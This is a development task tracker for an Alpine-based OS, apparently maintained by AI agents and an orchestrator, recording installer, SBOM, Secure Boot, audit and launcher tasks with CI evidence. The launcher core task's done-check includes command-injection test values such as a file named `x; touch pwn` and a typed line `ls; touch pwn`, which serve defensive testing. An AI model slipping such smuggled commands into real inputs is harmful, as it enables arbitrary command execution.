- Status: [x] done 2026-12-25: pull request 11, squash-merged after the other agent's review (changes requested on 186753f, then "no blocker on 5da3bdd") and CI run 51781956681 on the rebased head 7012e6f, log read by the orchestrator: `ci-list: 8 of 8 test(s) passed`, `PASS - test/sbom.sh`, `out/rangos.cdx.json: valid against bom-1.5.schema.json`, no failing check. Earlier evidence: run 51776452555 (47 apk packages and 3 crates, byte-identical across sbom, all and two host runs). History: attempt 1 failed in CI fetching the schema at test time (now vendored, two of three files; signed documents are refused); review round fixed a write that could report success without a file and a validator that accepted impossible dates. Not covered by the SBOM: packages installed after the build, the EFI stub in the UKI, statically linked Rust std and musl, overlay files. Follow-up: F42.
- Depends: T09.2
- Done-check: `./build.sh sbom` writes `out/<id>.cdx.json`, validates against the CycloneDX schema, lists every installed package of `apk info -v` with a SHA-256.
- Out of scope: kernel module level SBOM.

### T09.4 Secure Boot enrolment in OVMF [M4]
Secure Boot enrolment in OVMF. Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: T02.3
- Done-check: boot QEMU with an OVMF VARS file in Setup Mode, the ESP carrying `loader/keys/PRODUCT_ID/*.auth` and `secure-boot-enroll force`; after one reboot `efibootmgr`/`mokutil --sb-state` equivalent shows Secure Boot enabled and a UKI signed with the release cert boots, an unsigned copy is rejected.
- Out of scope: real hardware.

### T02.7 systemd-boot signed install, `loader.conf`, UEFI entry + fallback path [M4]
systemd-boot signed install, `loader.conf`, UEFI entry + fallback path. Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [ ]
- Depends: T09.4
- Done-check: OVMF boots with Secure Boot on and the signed loader; the boot entry list shows one `PRODUCT_NAME` entry; deleting the entry still boots through `\EFI\BOOT\BOOTX64.EFI`.
- Out of scope: Secure Boot enrolment itself (T09.4); the hardware matrix (T02.10).

### T09.5 Verify lockdown + hardening cmdline on `linux-lts` [M4]
Verify lockdown + hardening cmdline on `linux-lts`. Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: T02.7
- Done-check: in QEMU with Secure Boot on, `cat /sys/kernel/security/lockdown` shows `[integrity]` (or the task records that Alpine lts cannot, with the alternative); `sysctl` list of D09.11 matches.
- Out of scope: the signed loader install (T02.7); the secdb audit (T09.6).

### T09.6 `rang audit` and the CI secdb scan [M4]
`rang audit` and the CI secdb scan. Detail and decisions: `plan/design/09-security.md`.
- Status: [x] Done 2026-12-25, pull request 26 squash-merged (review by the other agent in three rounds: findings on 3386b2d and 76e79aa, fixed; no remaining blocker at 00ecba1). Evidence: VM run 51821139177 on 00ecba1 green, log read by the orchestrator, `ci-list: 22 of 22`, secdb-scan.sh 29 ok: `the scan fails on the vulnerable fixture: exit 1` with `the affected packages with the CVE ids and the fixed version` for core-vm, core-hw and desktop; `the scan passes on the clean fixture: exit 0` for the three; `booted image, vulnerable fixture: rang audit exits 1 and prints the CVE ids and the fixed version`; no verdict (exit 4, nothing on stdout) for a truncated, absent or other-branch database, a bad version in the inventory, an unknown branch with --db. The CI job fails on the fixture; on the real database a finding fails the step only with SECDB_STRICT=1, which the release gate (T10.8) must set. Not verified: a real finding against the live database; `edge` databases. Confirmed on main: run 51827767019 on 6535ad7, test and publish success, `ci-list: 24 of 24`, secdb-scan.sh 29 ok; report published (gh-pages 502f342).
- Depends: T09.3, T03.10
- Done-check: against a fixture db with a package below a `secfixes` version, `rang audit` prints the CVE and the fix version and exits 1; on the clean fixture exits 0; CI job fails on the fixture.
- Out of scope: the SBOM generator itself (T09.3); the hardening cmdline check (T09.5).

### T09.7 Root key ceremony + rotation runbook, with a drill [M4]
Root key ceremony + rotation runbook, with a drill. Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: T09.1
- Done-check: a document and a scripted drill that creates a root, issues a bundle with a subkey, rotates it, revokes the first and shows an old-client rejection of the revoked key (`os-verify` exit codes).
- Out of scope: the manifest/verifier format itself (T09.1); the release workflow (T11.5).

### T09.9 Independent rebuild verification job [M4]
Independent rebuild verification job. Detail and decisions: `plan/design/09-security.md`. **Narrowed by ruling 1.24/1.29 (re-design 2026-12-24): scope is the ISO release build only.** There is no installed-system image to rebuild and compare any more (02 D02.6 narrows the same way).
- Status: [ ]
- Depends: T02.2, T10.1
- Done-check: a second CI runner rebuilds the tagged **ISO** release and fails the job on a hash mismatch against the published manifest; run once green on a test tag.
- Out of scope: the reproducibility job in area 10 (T10.3); the release gate (T10.8).

### T11.1 Installer CLI skeleton `installer {next,step,plan,run,net-state,help,get,set}` with `--answers` [M2]
Installer CLI skeleton `installer {next,step,plan,run,net-state,help,get,set}` with `--answers`. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [x] Done 2026-12-25, pull request https://github.com/gdassori/rangos/pull/1 squash-merged as ecfd8cb. Evidence, read by the orchestrator in the log of CI run 51770780998 (3ba2f3e, the merged tree; the pull-request run on the merge ref also green): `test/installer.sh` all checks passed - `plan --dry-run` exits 0, prints the erase list, changes nothing (non-empty guest listing identical before/after, host image hash unchanged, no /run/installer); next/step/get/set/net-state/help checks ok; wrong confirm_name, missing passphrase_file and the boot medium refused with the disk unchanged; a run failing in `apk add` exits 1 and releases mounts and mapping; `installer run --answers test/answers.toml` installs; the installed disk boots twice to a login prompt, the created user logs in (wheel), `/` is /dev/mapper/rangos-root ext4 and /boot/efi is /dev/vda1 vfat, both in the generated /etc/fstab by UUID, kernel command line names the mapping; no generated secret in any output or serial log; boot test OS-READY 3.2 s; desktop smoke PASS. Two fresh read-only reviews: the first found F27-F31 (fixed in the branch), the second no blocker (F33 follow-up). Deviations: a raw sparse image stands in for qcow2; `findmnt`/`lsblk` are not in the image, the test reads /proc/mounts, /proc/partitions, `blkid` and a device hash; no /etc/crypttab (the initramfs unlocks from the kernel command line); the mapping name comes from PRODUCT_ID in os-release. Not verified: `test/smoke-desktop.sh --no-net`, `test/boot-disk.sh` standalone, a real USB boot (LoaderDevicePartUUID path), busybox-ash behaviour beyond what the CI run exercises. Orchestrator choices in the brief: POSIX sh reusing os-data-init; answers file a flat TOML subset; one install path.
- Depends: T04.12, T02.15
- Note: Plan change P1 (2026-12-24): dropped T02.7 (the optional signed Secure Boot path) from Depends; T04.12 and T02.7 had replaced the retired T04.2/T02.6.
- Done-check: `installer run --answers test.toml` does a classic install onto a blank qcow2 in the VM (partition, LUKS2+ext4, `apk add --root`, D11.1) and the next boot reaches a login prompt from the disk (`test/vm`); `installer plan --disk X --dry-run` prints the erase list and changes nothing (`lsblk` identical before/after). On that boot `findmnt /` shows the `PRODUCT_ID-root` LUKS mapping and `findmnt /boot/efi` the ESP, both from the generated `/etc/fstab` (and `/etc/crypttab` if used); a reboot keeps both (R19).
- Out of scope: views.

### T10.4 Matrix runner and `test/matrix.toml`, smoke suite [M2]
Matrix runner and `test/matrix.toml`, smoke suite. Detail and decisions: `plan/design/10-quality.md`.
- Status: [x] Done 2026-12-25, pull request 23 squash-merged (review by the other agent: no blocker at f6c48af, one minor defect, fixed in 05b0038 after a merge of main; the fix commit was read by the orchestrator and described on the pull request, it was not re-reviewed). Evidence: VM run 51813734480 on 05b0038 green, log read by the orchestrator: `ci-list: 17 of 17`, matrix-test.sh 84 ok; `test/matrix run --pr` ran the three pull-request cells (core-vm efi, core-vm iso, core-hw efi: pass) and printed its table; on the fixture a failing cell exits 1 after all cells ran and is named (also run independently by the reviewer). The network item of the core-hw cell is declared pending on T02.3 (F53) and shown as a skip. 15 cells declared, 5 runnable; nightly cells never run (no scheduled workflow); no physical machine. Confirmed on main: run 51816857988 on dcab67e, test and publish green, `ci-list: 18 of 18`, log read by the orchestrator (version.sh 58 ok, launcher-spike 15, agent.sh 32, matrix-test.sh 84, no FAIL line).
- Depends: T10.1, T10.2, T11.1
- Done-check: `test/matrix run --pr` runs the "every PR" cells and prints a table; failing one cell exits 1.
- Out of scope: the installer CLI itself (T11.1); the Wi-Fi emulation test content (T10.5).

### T11.3 Installer views (7 steps) and wrapper, with `vw run --until` [M2]
Installer views (7 steps) and wrapper, with `vw run --until`. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [x] done 2026-12-26: pull request 44 squash-merged as cd80a70 (review by the other agent: changes requested at baa27dd, unusable secrets found only after the disk was wiped, and two installs releasing each other's mounts; fixed in a4de2e5; no remaining blocker there). Run 51941948775 on a4de2e5 green, log read by the orchestrator, `ci-list: 38 of 38`, `UKI identical`, installer-run.sh 59 checks on stand-ins, installer-views.sh 85. A passphrase file that ends in a line break is now refused. Not verified: a second request during a real install; after KILL, leftover mounts block the next install until a restart; Wi-Fi join, Restart, Power off. Earlier record: Third CI attempt, allowed by the owner 2026-12-26, green: run 51923282436, log read by the orchestrator, `ci-list: 33 of 33`, `UKI identical`, installer-views.sh all ok: the seven views pass `vw check`; the seven steps driven through tmux with an answers file, the installed disk boots with the passphrase typed at the wizard; the decoy byte for byte unchanged and 0 writes; the decoy's name, a made-up name and no name refused. First two attempts (2026-12-25): run 51816271095, the worker's own defect (fixed in 3324f70); run 51819551506, `partition device nodes did not appear` inside the install: cause not proven; the view's polling is ruled out by the code and by a check, and F64's fix is on main since. Lands after pull request 43 (its test draws on the console where the wizard now starts), with a fresh run of both together. Differences from D11.1: `next` repeats the step; LUKS off is refused; tty2 is a passwordless root shell on the live medium; no secret field in the view language, so the wrapper asks. Not verified: Wi-Fi join, Restart and Power off. Pull request 43 landed; main merged into the branch without conflict (baa27dd): its run shows both together. Review by the other agent on baa27dd: changes requested, both points confirmed in the source by the orchestrator: an empty secret file is found only after the disk's table is erased; no lock covers the checks, the status and the cleanup, and two installs would share /mnt and the mapper. Back with its worker for one review round (one push). Run 51931832480 on baa27dd (before that round) green, `ci-list: 37 of 37`, installer-views.sh 85 and launcher-tui.sh 36: wizard and launcher work in one image. Review round pushed: a4de2e5, run 51941948775.
- Depends: T07.3, T11.1
- Done-check: `vw check /usr/share/PRODUCT_ID/installer/*.view` exits 0; tmux-driven test goes through all 7 steps with an answers file; a decoy disk is untouched; typing a wrong disk name refuses.
- Out of scope: the installer CLI skeleton logic (T11.1); the agent guidance pane (T11.4).

### T11.4 Agent guidance profile in the installer (F1 pane) [M2]
Agent guidance profile in the installer (F1 pane). Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T11.3, T06.1
- Done-check: with a stub agent the pane runs `lsblk` but `installer run` is refused by the profile.
- Out of scope: the installer views themselves (T11.3); the agent plug-in API (T06.8).

### T11.5 Release workflow: artifacts, `SHA256SUMS`, minisign signatures, manifest per channel, Pages publish, 2 GiB limit check [M4]
Release workflow: artifacts, `SHA256SUMS`, minisign signatures, manifest per channel, Pages publish, 2 GiB limit check. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T09.7, T10.1
- Done-check: a dry-run on a tag in a test org publishes the ISO release artifacts; `minisign -V` verifies `SHA256SUMS.minisig`; tampering one byte fails verification (narrowed by ruling 1.24/X21.5; the update check moved to T11.17).
- Out of scope: the manifest format itself (T09.1); the update client (T11.6).

### T02.11 Channels and manifest publishing [M3]
Channels and manifest publishing. Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [-] Retired (ruling 1.24/X21.5): signed-manifest channel publishing for the installed system: superseded by D02.11 (channels are apk repo branches, 09/11 own the repo); the ISO release itself is covered by T11.5's SHA256SUMS/minisign instead.
- Depends: none
- Done-check: n/a
- Out of scope: n/a

### T11.6 `rang update check|apply|status|rollback` client [M3]
`rang update check|apply|status|rollback` client. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [-] Retired (ruling 1.24/X21.5): `rang update check|apply|status|rollback` against a signed manifest and A/B slots: superseded by T11.17 (`apk`-based update) and 09 D09.14 (no `rollback`: no slot to roll back to).
- Depends: none
- Done-check: n/a
- Out of scope: n/a

### T11.7 `usb.sh` / `rang usb write` with verification [M4]
`usb.sh` / `rang usb write` with verification. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T11.5, T03.10
- Done-check: write to a loop file and a real stick, `cmp` of the first 64 MiB, refuses a mounted disk (test with a loop device mounted); shellcheck clean.
- Out of scope: the live-USB persistence layout (T04.7); the release workflow (T11.5).

### T11.14 `rang update check`/`apply` detects revoked hashes and queues `rang sb revoke` (QV9 decides prompt or automatic) (09 D09.4/D09.6, R9, QV9) [M3]
`rang update check`/`apply` detects revoked hashes and queues `rang sb revoke` (QV9 decides prompt or automatic) for every hash in a manifest's `revoked_pe_hashes`. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [-] Retired (ruling 1.24/X21.5): revoked-hash queueing from a per-machine update manifest: there is no such manifest for the installed system any more (09 D09.14); `rang sb revoke` itself is unaffected, only this automation is retired.
- Depends: none
- Done-check: n/a
- Out of scope: n/a

### T11.15 Partial-install detection in `installer plan` (R11.8, renumbered from R12) [M2]
Partial-install detection in `installer plan` (R11.8, renumbered from R12). Detail and decisions: `plan/design/11-distribution.md`. **Updated partition name and detection signature per R11.8/04 D04.12/D04.14 (mechanical fix, 2026-12-24, 00-conflicts C23).**
- Status: [ ]
- Depends: T11.1
- Done-check: a QEMU disk left with only `PRODUCT_ID-esp` (no `PRODUCT_ID-root`, renamed per 04 D04.12, or with `/etc` git having no commit) from an interrupted `installer run` is detected by the next `installer plan --disk D`, which reports "partial install found" and offers wipe-and-restart explicitly, refusing to continue in the half-finished state without that confirmation; a clean disk is unaffected.
- Out of scope: data recovery from the partial state.

### T11.20 Firmware picker in the installer: detect the machine, install its `linux-firmware-<vendor>` packages (F61, X21.4) [M3]
Added 2026-12-25 from finding F61: the picker that R02.7 and X21.4 attribute to the installer was never a task, and T11.1 was done without it, so an installed system carries no firmware. Detail and decisions: `plan/design/11-distribution.md` (D11.1, the hardware step), `plan/design/02-boot-image.md` (R02.7 and the measured sets of T02.16).
- Status: [x] done 2026-12-26: pull request 50 squash-merged as 93bcc69 (review by the other agent at de1e07e: no blocker). Run 51951391583 on de1e07e green (second attempt), log and diff read by the orchestrator: `ci-list: 43 of 43`, `UKI identical`, `the installed system names exactly the firmware packages plan showed`, an empty and an unknown description handled, the four recorded sets matched (the microcode package comes on top of them). Not verified: real hardware, microcode loading, devices on ACPI, I2C, SDIO. `sof-firmware`: F82.
- Depends: T11.1, T02.16
- Done-check: in QEMU with a described machine (a fixture of PCI and USB ids and of the firmware names its modules ask for), `installer plan` prints the firmware packages it picked and why, and the installed disk has exactly those packages and no `linux-firmware-none`; with an empty description the pick is empty and `installer plan` says so; a device the map does not know is reported by name and never silently dropped; for each machine set of T02.16 the pick equals the recorded set and stays under T02.16's bound; processor microcode is picked for the detected vendor.
- Out of scope: firmware not packaged in the pinned branch; a full hardware database; drivers (kernel modules) themselves (D02 module list).

### T11.21 The installed system has the network of the live medium: NetworkManager, iwd, the joined Wi-Fi (F84) [M3]
New 2026-12-26 from finding F84. Detail and decisions: `plan/design/03-base-system.md` (D03.1, D03.5), `plan/design/11-distribution.md` (D11.1).
- Status: [~] with a worker since 2026-12-26 (branch task/T11.21). First CI run 51997765768 on 83a859c (main with T05.13, T02.18 and F91 merged in) under way; its new test passes locally under emulation, `agent.sh` and the node part of `mise.sh` can only be judged in CI. Run 51997765768 red, 50 of 51 (first attempt): `test/installer-firmware.sh` still expects the package set without NetworkManager; everything else green, its own network test included. Back with the worker. Second run 52010006164 on da4be91 under way: the firmware test takes the network packages from the installer. Run 52010006164 green, 51 of 51, log read by the orchestrator: every line of the Done-check. The pull request follows the worker's report. In review: pull request 64 (da4be91). Cost on the disk: 211 to 246 MiB, 67 to 125 packages. Seen by the worker: `os-status` is not on the installed disk either; it comes with os-netstate, in whichever of T08.2 and T11.21 lands second. Review of da4be91: a Wi-Fi profile is copied when nothing is known of a join; back with the worker (proof of the join, the real paths asked of git, no file name in an error, who may read a passphrase through NetworkManager). The review changes are on the branch: run 52023836229 on 83de546 under way; to be watched there: `the start does not wait for the network`, which the worker's slow machine could not show. Review of 83de546: one point left, with the worker: what is at the destination already is never written or removed.
- Depends: T03.9, T11.20
- Done-check: after `installer run`, the installed disk starts with NetworkManager as the only manager and `nmcli -t device` shows `eth0:ethernet:connected`, without a wait at boot; a Wi-Fi network joined on the live medium is on the installed disk with its passphrase, in a file of mode 0600 owned by root that no commit of `/etc` holds (X22) and that appears in no log and no output; an installation over cable carries nothing over; the time is kept by chronyd and the log by syslog as on the live medium; `rang diff` is clean after the first start.
- Out of scope: a Wi-Fi association in a test (T03.1); the status line (T08.2).

### T04.7 Live-USB writer layout and persistence creation (shared code with T04.2) [M4]
Live-USB writer layout and persistence creation (shared code with T04.2). Detail and decisions: `plan/design/04-storage.md`.
- Status: [ ]
- Depends: T11.7 (was T04.2, retired by the re-design; mechanical fix 2026-12-24)
- Done-check: write a stick image to a raw file, boot it under QEMU, create persistence, reboot, the file written before the reboot is present.
- Out of scope: raw-ISO persistence.

### T08.10 `rang session` [M3]
`rang session` (new, X21.8/X21.9: the on-demand replacement for the retired boot-time tmux session, T08.8). Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [x] done 2026-12-26: pull request 49 squash-merged as ea0b6a1 (reviews by the other agent at b19a42d and at 299e341, which has main merged in: no blocker). Run 51965003289 on 299e341 green, log read by the orchestrator: `ci-list: 45 of 45`, `UKI identical`, session.sh 42 ok (an earlier 43 in this plan was a wrong count). On the live medium; on the installed system (tmux, `os-status`, bash) with T08.1. main at ea0b6a1: run 51972822965 green, published (fa7fd93).
- Depends: T03.10 (dispatcher skeleton), T08.1 (bash login shell; the area file's own text names T03.9, but the bash-login-shell behaviour this task needs is T08.1's done-check, not T03.9's core-hw/desktop service overlay; fixed 2026-12-24 to keep the milestone order valid)
- Done-check: from a fresh `bash -l` login (no tmux running), `rang session` creates the 2-window layout of D08.2 and attaches to it; running it again while attached/detached re-attaches instead of creating a second session (`tmux ls` still shows one session named `PRODUCT_ID`); `rang session --json` exits 0 with the documented fields; nothing starts this automatically at login (`test/run.sh 'pgrep tmux'` after a fresh boot, before any manual `rang session` call, finds nothing).
- Out of scope: the tmux keybindings and window content themselves (D08.2, already specified).
- Note 2026-12-25 (ruling 1.36, D08.10): unchanged, including "nothing starts this automatically at login"; once T08.15 lands the fresh login is the launcher, whose `session` row runs this command, and the Done-check's "from a fresh `bash -l` login" reads "from a shell". The `M-Space` popup content is T08.17.

### T08.11 Design of the launcher as the default surface (ruling 1.36) [M3]
Design of the launcher: a small text box with autocompletion that launches programs, the default surface of the OS in place of a terminal, good-looking and in line with the OS. Detail: `plan/design/08-session-ui.md`.
- Status: [x] Done 2026-12-25, pull request 7 (squash). D08.10 in `plan/design/08-session-ui.md`: one launcher built in Rust (core + text skin + layer-surface skin under sway), argv never a shell, `ao` offer for a not-installed command, views through `vw run`, free text to the agent only on an explicit Enter, a shell one key away; candidates compared (own versus six existing components; a spike measured 446 KiB with the TUI library linked and 1.24 ms p95 to rank 15,000 candidates); build tasks T08.12-T08.20 added; notes on T08.1, T08.3, T08.10; questions Q08.4-Q08.6 for the owner in `13-questions.md`; mock-up `plan/notes/launcher-mockup.html` with four PNGs, two of them looked at by the orchestrator (desktop dark, TTY dark: coherent, readable). `check-plan.py` RESULT OK. Not measured: package sizes and dependencies of the candidate components (T08.12); the surface skin's size and memory are estimates. Noted: D08.7's error colour computes to 6.5:1 against its own 7:1 target (F37).
- Depends: T03.10
- Done-check: `plan/design/08-session-ui.md` has a decision D08.10 covering: where the launcher runs in each variant (TTY and desktop) and what the user sees after login; the candidates considered with a measured or cited basis and the choice; completion sources (installed commands, `ao` catalogue, views, history) and ranking; what Enter does for a program, an `ao` package not yet installed, a view, free text for the agent; how a terminal is still reached; look (palette, type, motion) tied to D08.7; size and dependency cost in the image; accessibility and keyboard table (D08.9); the changes to D08.1-D08.4 and to the tasks T08.1, T08.3, T08.10 with new build tasks (ids, Depends, Done-check, Out of scope) added here; the open questions for the user listed in `plan/design/13-questions.md` with a recommendation each; `python3 plan/check-plan.py` prints RESULT OK; a mock-up (HTML or image under `plan/notes/`) of the launcher in both variants.
- Out of scope: building it (the new tasks); the agent's own UI (area 6); theming beyond D08.7.

### T08.12 Spike: launcher candidates measured, console capabilities checked (D08.10) [M3]
Replace the unmeasured columns of the candidates table of D08.10 with numbers, and check what the Linux console can draw, before any launcher task builds on either (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [x] Done 2026-12-25, pull request 19 squash-merged as 1f182b0 (review by the other agent: no blocker for the measurement scope at 451df6c; main merged in by the orchestrator, the test in test/ci.d/T08.12.list). Evidence: VM runs 51787757925 (first head) and 51809139386 (451df6c), both green, logs read by the orchestrator; on 451df6c `ci-list: 12 of 12`, launcher-spike.sh 15 ok: the six candidates measured on Alpine v3.25 (none absent) and copied into D08.10 with branch and date; ten glyphs stored on vt1 with the kernel's font, nine of ten after setfont of the D03.7 fonts (U+258C stored as `#`); the palette escape honoured, 16 of 16; Alt+Enter gives `1b 0d`. Deviations from the Done-check: the literal apk command cannot run in the live image (no repositories file), the test reads the pinned index itself; Alt+Enter was injected at the guest's event device (the guest keymap, not physical scan codes), not read with `showkey -a` by a person. After the merge the orchestrator wrote the tracked corrections into D08.10 (ruling 1.42: rofi's reason, the selected-row mark, the decision; the dummy-console measurement told apart from the boot since F49). Left, from the review: the candidate measurements need the network on every CI run; the reviewer recommends moving them to an explicit refresh (finding F57). Confirmed on main: run 51816857988 on dcab67e, test and publish green, `ci-list: 18 of 18`, log read by the orchestrator (version.sh 58 ok, launcher-spike 15, agent.sh 32, matrix-test.sh 84, no FAIL line).
- Depends: none
- Done-check: `NET=1 test/run.sh 'for p in fuzzel bemenu tofi wofi rofi fzf; do apk fetch --simulate --recursive $p | tail -1; apk info -s $p; apk info -R $p; done'` exits 0 and its output (installed size, dependency list, total download per candidate, or "absent from the branch") is copied into the candidates table of D08.10 with the Alpine branch and the date; `test/run.sh 'printf "\342\224\214\342\224\200\342\224\220\342\224\202\342\224\234\342\224\244\342\224\224\342\224\230\342\226\214\302\267" > /dev/tty1; cat /dev/vcs1 | head -c 200 | od -c | head'` shows the ten glyphs of D08.10 stored on vt1 (none replaced by `?`), and the same check after `setfont` of the D03.7 console font passes or the task records which glyph is missing; a note in D08.10 records whether the console honours the 16-colour palette escape and which bytes `Alt+Enter` produces on vt1 (read back with `showkey -a` driven by QEMU `sendkey`).
- Out of scope: building any launcher code; choosing again between the candidates unless a measured number contradicts D08.10 (then: a finding and a question, not a silent change).

### T08.13 Launcher core: index, matcher, ranking, resolver, `rang launcher query` (D08.10) [M3]
The library crate `launcher` in the `views/` workspace and the `rang launcher query|bench` verbs: the five sources, the ranking and the row-to-argv resolver of D08.10, with no drawing code (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [x] done 2026-12-26: pull request 36 squash-merged as ed81af9 (reviews by the other agent: no remaining blocker at 0e9aa4e, and at 2dcb7c8 for the changes since). Evidence, run 51863530162 on 2dcb7c8, `ci-list: 30 of 30`, launcher.sh 20 ok: `cargo test -p launcher in the build: test result: ok. 47 passed`; the four ranking tests and the four injection tests by name; `query tm: the first row is the program tmux, argv from an absolute path`; `query with an empty line: a JSON array, rc=0`; `bench: 15000 candidates`, `index_ms 11.15 <= 30`, `keystroke_p95_ms 0.99 <= 16`, `within_budget true, exit status 0`; `one constructor of a shell argv: resolve.rs, the typed line as one element after -lc`; `os-launcher is 643400 bytes`; on both boots of an installed disk the helper is there and answers; `UKI identical`. Limits recorded: no image ships views, the commands database or the package index, so only program rows appear (F63, F67); the typed-line row follows F71. To confirm on main's next run. History: [~] in review 2026-12-25: pull request 36 (92830a3, 871f804, cc7cde9, merge c3562d0). CI run 51834275987 on c3562d0 green, log read by the orchestrator: `ci-list: 26 of 26`, launcher.sh 19 ok; `46 passed; 0 failed`; the four ranking fixtures and the four injection cases by name; `query tm: the first row is the program tmux, argv from an absolute path`; `rc=0`; `index_ms 14.28 <= 30 (first 30.71, p50 13.66, max 14.98)`; `keystroke_p95_ms 0.97 <= 16`; `os-launcher is 643400 bytes (budget 1572864)`; `UKI identical`. The first run of the branch (51826161912) failed on a real defect (the cache created under a home that did not exist), fixed in cc7cde9. The Done-check's own grep for a shell cannot match `bash -lc`; the test adds a wider one. The typed-line row cannot run on the image (F71). Waiting for the other agent's review. Review by the other agent at c3562d0: one integration gap, confirmed (the installer copies `rang` but not `/usr/libexec/os/os-launcher`, so `rang launcher` fails on the installed system), and one unit test that assumes who owns `/` (45 of 46 for the reviewer). Both fixed in this pull request, with the merges of main after T07.4 and F66. Fix round with the worker. Head 0e9aa4e (merges of main after T07.4 and F66; fix a8a1aaf): run 51843007893 green at the first attempt, `ci-list: 28 of 28`, `UKI identical`, `47 passed`; on both boots of the installer test: `/usr/libexec/os/os-launcher is on the installed system, 755 root:root`, `rang launcher query --json gi: the first row is the program git, argv from an absolute path`, the empty query exits 0, the cache is the user's, mode 600. The cache-ownership unit test reads a real owner. Noted: no image ships views, the commands database or the package index, so the launcher's installable and view rows are empty everywhere (F67, F63). Re-review asked. After T05.11 landed (908c2f2) the branch conflicts with main in cli/src/lib.rs and docs/man/rang.1: back to the worker for a merge; the reviewer was told the posted head is not the one to accept. Review by the other agent: no remaining blocker on 0e9aa4e (47 of 47 launcher tests in the environment where `/` is the runner's; both findings closed; F63, F67 and F71 kept separate). The merge gate then needs green CI on the head that holds the merge of main; the orchestrator checks that this head adds only main and the resolution of the two conflicts. The merge of main is made locally by the worker (ad907da, not pushed): it fails `help_fits_budget` (26 lines with `launcher`), finding F73. Waits for F73 to land, then merges main. Head 2dcb7c8 (merges of main after T05.11, F64, T06.8, F73; the launcher's row in group `session`; `rang launcher --help` answered without starting the helper; the every-verb help test covers it, no skip): run 51863530162 green, `ci-list: 30 of 30`, launcher.sh 20, the installed-disk lines unchanged, `UKI identical`; the booted image prints the compact help for the first time (seven groups). The orchestrator compared the pull request's own change at 0e9aa4e and now and posted the four differences; since they are more than a conflict resolution, the reviewer was asked to look at them before the merge. Confirmed on main: run 51869683585 on ed81af9, test and publish success, `ci-list: 30 of 30`, launcher.sh 20.
- Depends: T03.10, T05.5
- Done-check: `cargo test -p launcher` passes: the ranking fixtures (exact > prefix > word start > subsequence; installed above installable in the same class; frecency with a scripted history; pins first) and the injection table (a file named `x; touch pwn` in a `PATH` directory, a `.desktop` `Exec` with quotes and field codes, a view title holding an escape sequence, the typed line `ls; touch pwn`: each resolves to an argv with the hostile text as one element or is refused, and no `pwn` file exists afterwards). `test/run.sh 'rang launcher query --json tm | head -c 400'` prints a JSON array whose first row has `"kind":"program"`, `"name":"tmux"` and an `argv` starting with an absolute path; `test/run.sh 'rang launcher query --json ""; echo rc=$?'` prints `rc=0`; `test/run.sh 'ip link set eth0 down 2>/dev/null; rang launcher bench'` prints `index_ms` <= 30 (warm) and `keystroke_p95_ms` <= 16 for 15 000 candidates and exits 0 (non-zero over budget); `git grep -nE 'sh", *"-c|Command::new\("(sh|bash)"\)' views/launcher/src` finds only the one shell-row constructor.
- Out of scope: any drawing (T08.14); running an action; the `ao which --json` fields themselves (T05.6); `vw list --ranked` (T07.6).

### T08.14 Launcher text skin and plain mode (D08.10) [M3]
The ratatui text skin of the launcher (box, rows, footer, status fields, keys of D08.10), running a program in the foreground and coming back, and the line-prompt plain mode (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [x] Done 2026-12-26, pull request 43 squash-merged as f264d4d (review by the other agent: no remaining blocker on a46b15c; main merged since without conflict, 1465c6e). Evidence: VM run 51927066387 on 1465c6e, log read by the orchestrator, `ci-list: 34 of 34`, `UKI identical`, launcher-tui.sh 36 ok, launcher.sh 21; the Done-check's clauses, each with its line: `cargo test -p launcher` 74 passed (box of 76 columns, selected row, footer argv, sanitised names); `after 'tm': a row tmux with kind program, selected, and a footer starting 'Enter  run /usr/bin/tmux'`; `Enter ran the fixture: it wrote 'ran' and its three arguments, one line each`; `the launcher box is on the screen again 1.58 s after Enter`; `a fixture exiting 3 leaves '[exit 3] press a key'`; `Esc clears the box`; plain mode with the numbered matches, `would run: /usr/bin/tmux`, `grep -c ESC is 0`; `os-launcher: 959088 (at most 1572864)`; `first_frame_ms 1.90 <= 80`. Also drawn on the real console vt1. Not verified: the status fields updating, the Alt keys, real hardware. Install, view, system and agent rows are shown only (T08.16, T08.17). History: two failed CI attempts on 2026-12-25 (a cursor query vt1 never answers; the test read /dev/vcsu1 with a read size the device refuses), third allowed by the owner 2026-12-26. Noticed by the worker, not fixed: `vw run` clears the terminal after SIGCONT with the same cursor query, and the terminal library spins on a hung-up terminal. Confirmed on main: run 51931706680 on f264d4d green, report published (ffefadf), `ci-list: 36 of 36`, launcher-tui.sh 36, no FAIL line.
- Depends: T08.13, T07.3
- Done-check: `cargo test -p launcher` passes the `TestBackend` buffer tests (the 76-column box, selected row, footer argv, sanitised names). A `test/ci.list` line drives the VM through tmux as `test/tui.py` does: after `tmux send-keys 'tm'` `capture-pane` shows a row `tmux` with kind `program` and a footer starting `Enter  run /usr/bin/tmux`; `send-keys` of a fixture name and Enter runs the fixture (it writes `ran <argv>` to a file, one line per argument) and `capture-pane` shows the launcher box again within 2 s; a fixture exiting 3 leaves `[exit 3] press a key`; `Esc` clears the box. `test/run.sh 'printf "tm\t\n" | TERM=dumb rang launcher --plain --dry-run'` prints the numbered matches and the argv it would run, with no escape sequence in the output (`grep -c $'\033'` is 0). `test/run.sh 'stat -c %s /usr/libexec/os/os-launcher'` is at most 1572864. Start to first frame, measured by the binary (`--print-timings`), is at most 80 ms in the VM.
- Out of scope: greetd wiring (T08.15); install, view, system and agent rows (T08.16, T08.17); the desktop (T08.18).

### T08.15 Launcher as the default surface of the TTY variants: `session-tty`, fallback, shell key (D08.10, Q08.4) [M3]
